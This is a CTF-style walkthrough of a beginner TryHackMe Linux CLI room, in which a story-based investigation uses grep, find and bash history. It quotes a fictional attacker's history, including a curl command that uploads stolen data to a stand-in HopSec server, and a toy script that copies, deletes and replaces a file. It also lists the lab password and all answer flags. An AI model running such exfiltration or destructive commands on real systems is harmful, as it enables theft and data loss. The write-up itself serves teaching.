# Linux CLI - Shells Bells

![40 Linux CLI - Shells Bells](../assets/linuxcli-aoc2025-o1fpqkvxti.jpg)

- **Room:** https://tryhackme.com/room/linuxcli-aoc2025-o1fpqkvxti
- **Difficulty:** Easy (Beginner)
- **Type:** Advent of Cyber 2025 Day 1 — guided Linux CLI investigation on a deployed machine (split-screen terminal or SSH)
- **Creator:** Not stated on the room page
- **Official description:** "Explore the Linux command-line interface and use it to unveil Christmas mysteries."

## Learning objectives

- Learn the basics of the Linux command-line interface (CLI)
- Explore its use for personal objectives and IT administration
- Apply your knowledge to unveil the Christmas mysteries

## Tools used

TryHackMe AttackBox or your own machine over OpenVPN (SSH: `ssh mcskidy@MACHINE_IP`, password `AoC2025!`), Linux terminal — `echo`, `ls`, `cat`, `cd`, `pwd`, `grep`, `find`, `sudo su`, `whoami`, `history` — and a web browser (Firefox on the target machine) to view the wishlist at `http://MACHINE_IP:8080`

## Diagrams

### The investigation flow — from first command to root history

```mermaid
flowchart TD
    A[Start machine\ntbfc-web01] --> B[echo, ls, cat README.txt\nMcSkidy hid a guide]
    B --> C[cd Guides + ls -la\nfind hidden .guide.txt]
    C --> D[cat .guide.txt\ncheck /var/log, look for eggs]
    D --> E[grep "Failed password" auth.log\nbrute force on socmas]
    E --> F[find /home/socmas -name *egg*\neggstrike.sh found]
    F --> G[cat eggstrike.sh\nwishlist stolen & replaced]
    G --> H[sudo su + history\nroot bash history flag]
    H --> I[Side Quest 1\nMcSkidy's hidden note]
```

*Diagram: the room is one linear investigation — each command's output points to the next step, from the hidden guide to the attack script to the root shell history. Diagram created for this writeup.*

### The attack chain the CLI uncovers

```mermaid
flowchart LR
    subgraph Attacker["Sir Carrotbane / HopSec"]
        BF[Brute force\nsocmas login]
        EX[eggstrike.sh\nexfiltrate + destroy\n+ replace wishlist]
        UP[curl upload to\nfiles.hopsec.thm]
    end
    subgraph Defender["Your investigation"]
        G[grep auth.log]
        F[find eggstrike.sh]
        H[history in /root]
    end
    BF --> EX
    EX --> UP
    G --> BF
    F --> EX
    H --> UP
```

*Diagram: every attacker step leaves a trace a basic CLI command can find — grep exposes the brute force, find exposes the script, and bash history exposes the exfiltration. Diagram created for this writeup.*

## Methodology

Start the machine and connect either through the split-screen terminal in the browser or by SSH from your own VPN-connected machine:

```bash
ssh mcskidy@MACHINE_IP
```

Password: `AoC2025!`. You land in McSkidy's home directory, `/home/mcskidy`, on the server `tbfc-web01`.

### 1. Introduction — the story

McSkidy has been kidnapped, Wareville's defences are faltering, and Christmas hangs by a thread. The first lead points to **tbfc-web01**, a Linux server processing Christmas wishlists. Somewhere in its data lie traces of McSkidy's final actions — and clues to King Malhare's plan for EASTMAS.

**Answer — Task 1 (Introduction) has no graded question; start the machine and connect.**

### 2. Working with the Linux CLI — first commands

There is no graphical interface on the server, so everything happens in the terminal. Run your first commands:

```bash
echo "Hello World!"
ls
cat README.txt
```

`echo` prints text back, `ls` lists the directory contents (`Desktop`, `Downloads`, `Guides`, `README.txt`, …), and `cat README.txt` prints McSkidy's note: she spotted yet another "Eggsploit" on the servers, planned to write a security guide by tomorrow, and hid it from plain view.

**Answer — "Which CLI command would you use to list a directory?": `ls`**

### 3. Navigating the filesystem — the hidden guide

Your journey began in McSkidy's home directory (verify with `pwd`). The `Guides` directory is the obvious place to look:

```bash
cd Guides
ls
```

The directory looks empty — but in Linux, files starting with a dot (`.`) are hidden from a plain `ls`. The `-a` flag shows them, and `-l` adds details such as permissions and owner:

```bash
ls -la
cat .guide.txt
```

The hidden `.guide.txt` reads:

> I think King Malhare from HopSec Island is preparing for an attack. Not sure what his goal is, but Eggsploits on our servers are not good. Be ready to protect Christmas by following this Linux guide: Check /var/log/ and grep inside, let the logs become your guide. Look for eggs that want to hide, check their shells for what's inside!

**Answer — flag: `THM{learning-linux-cli}`**

### 4. Grepping the logs — failed logins

The guide points to `/var/log/`, where Linux stores security events. Log files are huge, so instead of reading them with `cat`, filter with `grep`:

```bash
cd /var/log
ls
grep "Failed password" auth.log
```

The output shows many failed logins for the `socmas` account, all from HopSec:

```
2025-10-13T01:43:48 tbfc-web01: Failed password for socmas from eggbox-196.hopsec.thm
[...]
```

Someone was brute-forcing the SOC-mas Christmas ordering platform from HopSec Island.

**Answer — "Which command helped you filter the logs for failed logins?": `grep`**

### 5. Finding the files — the Eggstrike script

Following the guide's second hint ("look for eggs that want to hide"), search the compromised `socmas` user's home directory with `find`:

```bash
find /home/socmas -name *egg*
```

This returns one hit:

```
/home/socmas/2025/eggstrike.sh
```

**Answer — this step has no graded question; the `find` command locates the attack script.**

### 6. Analysing the Eggstrike — what the script does

Files ending in `.sh` are shell scripts — lists of CLI commands. Read it:

```bash
cd /home/socmas/2025
cat eggstrike.sh
```

```bash
# Eggstrike v0.3
# © 2025, Sir Carrotbane, HopSec
cat wishlist.txt | sort | uniq > /tmp/dump.txt
rm wishlist.txt && echo "Chistmas is fading..."
mv eastmas.txt wishlist.txt && echo "EASTMAS is invading!"
```

The script steals the Christmas wishes (unique items piped into `/tmp/dump.txt`), deletes the original `wishlist.txt`, and replaces it with `eastmas.txt` — fake EASTMAS wishes under the original filename. The special symbols at work: `|` pipes one command's output into the next, `>` redirects output into a file, and `&&` runs the second command only if the first succeeded. You can see the corrupted wishlist yourself by opening `http://MACHINE_IP:8080` in Firefox on the target machine.

**Answer — flag: `THM{sir-carrotbane-attacks}`**

### 7. System utilities and the root user

Hundreds of CLI commands manage a system — `uptime` for how long it has been running, `ip addr` for its IP address, `ps aux` for running processes. Some files need root, for example the password hashes in `/etc/shadow`:

```bash
cat /etc/shadow
cat: /etc/shadow: Permission denied
```

Root is the ultimate Linux user and can do anything on the system. Switch to root with `sudo su` and back to McSkidy with `exit`; check who you are at any time with `whoami`:

```bash
sudo su
whoami
```

```
root
```

**Answer — "Which command would you run to switch to the root user?": `sudo su`**

### 8. Bash history — Sir Carrotbane's traces

Every command a user runs is saved in a hidden history file — `/home/mcskidy/.bash_history` for McSkidy, `/root/.bash_history` for root — readable with the `history` command or directly with `cat`:

```bash
cd /root
cat .bash_history
```

```
curl --data "@/tmp/dump.txt" http://files.hopsec.thm/upload
curl --data "%qur\(tq_` :D AH?65P" http://red.hopsec.thm/report
[...]
```

The history shows the stolen wishlist being exfiltrated to HopSec's server, and a second, obfuscated `curl` reporting back to the HopSec command server — with Sir Carrotbane's parting flag hidden in it.

**Answer — flag: `THM{until-we-meet-again}`**

### 9. Side Quest 1 — McSkidy's hidden note (optional)

For intermediate players, McSkidy left another clue in `/home/mcskidy/Documents/` — a hidden note that opens the key for Side Quest 1. It is a three-part puzzle (environment variables via `printenv`, an old commit in a backup git repo at `~/.secret_git.bak`, and a hidden string in an image in `/home/eddi_knapp/Pictures/`), whose three fragments combine into the passphrase for McSkidy's GPG-encrypted note, `mcskidy_note.txt.gpg`. The decrypted note points to the corrupted wishlist on port 8080 and a base64 ciphertext to decode with an `UNLOCK_KEY` using OpenSSL AES-256-CBC.

**Answer — the Side Quest 1 prompt has no graded answer in the main room; it is an optional bonus challenge.**

### 10. Enjoyed investigating? — further reading

The room closes by recommending TryHackMe's **Linux Logs Investigations** room for more of the same.

**Answer — no graded answer; a recommendation, not a question.**

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Which CLI command would you use to list a directory? | `ls` |
| 2 | What flag did you see inside of McSkidy's guide? | `THM{learning-linux-cli}` |
| 3 | Which command helped you filter the logs for failed logins? | `grep` |
| 4 | What flag did you see inside the Eggstrike script? | `THM{sir-carrotbane-attacks}` |
| 5 | Which command would you run to switch to the root user? | `sudo su` |
| 6 | Finally, what flag did Sir Carrotbane leave in the root bash history? | `THM{until-we-meet-again}` |
| 7 | Side Quest 1 — check McSkidy's hidden note in /home/mcskidy/Documents/ to get access to the key | No answer needed — optional bonus challenge |
| 8 | Enjoyed investigating in a Linux environment? Check out the Linux Logs Investigations room | No answer needed — recommendation, not a question |

Note: the room page itself does not list its difficulty or creator, and the question list above follows the room's own "Answer the questions below" section as reproduced in the CrackingStation walkthrough. Two of the flags are single-sourced in text: `THM{learning-linux-cli}` and `THM{sir-carrotbane-attacks}` appear as plain text only in the CrackingStation walkthrough — the DEV and Medium walkthroughs show the same two flags only in screenshots, so their values are corroborated visually but not in a second text source. `THM{until-we-meet-again}` is confirmed in text by three walkthroughs (CrackingStation, DEV Debug/Medium, and a second Medium writeup). One more caution: the CrackingStation "Answer the questions below" block contains a copy-paste error — it lists `ls` as the answer to "Which command helped you filter the logs for failed logins?" and repeats the list-a-directory question. The correct answer is `grep`, confirmed by four other walkthroughs and by the room's own teaching text ("Run `grep "Failed password" auth.log`"). The Side Quest 1 flag/key is not published as a plain-text answer in any walkthrough used here — the walkthroughs describe the three-easter-egg puzzle and the decryption method instead — so no Side Quest flag value is claimed in this writeup.

## Key takeaways

- The Linux CLI is the incident responder's main tool on a server with no GUI: `echo`, `ls`, `cat`, `cd`, and `pwd` cover first contact with any unfamiliar machine.
- Hidden files (dot-prefixed) are invisible to a plain `ls` — `ls -la` is the habit that finds them, whether they hide a defender's guide or an attacker's malware.
- Logs are too big to read by hand: `grep` for a pattern (`"Failed password"`) turns thousands of lines into one clear finding — a brute-force attack from a single hostile host.
- `find` searches by filename across a whole tree, which is how one suspicious word (`egg`) leads straight to the attack script.
- Shell scripts (`.sh`) are just lists of CLI commands — reading one line by line (`|`, `>`, `&&`) reveals exactly what the attacker did: exfiltrate, delete, replace.
- Privilege matters: `/etc/shadow` is unreadable as a normal user, and `sudo su` + `whoami` is how you confirm you are root.
- Bash history is forensic gold — attackers who forget to clear it leave their exfiltration commands, destinations, and even flags behind in `/root/.bash_history`.
- Every step of this attack left a trace a basic command could find: the investigation is a chain where each answer points to the next question.

## Sources

- Official room: https://tryhackme.com/room/linuxcli-aoc2025-o1fpqkvxti
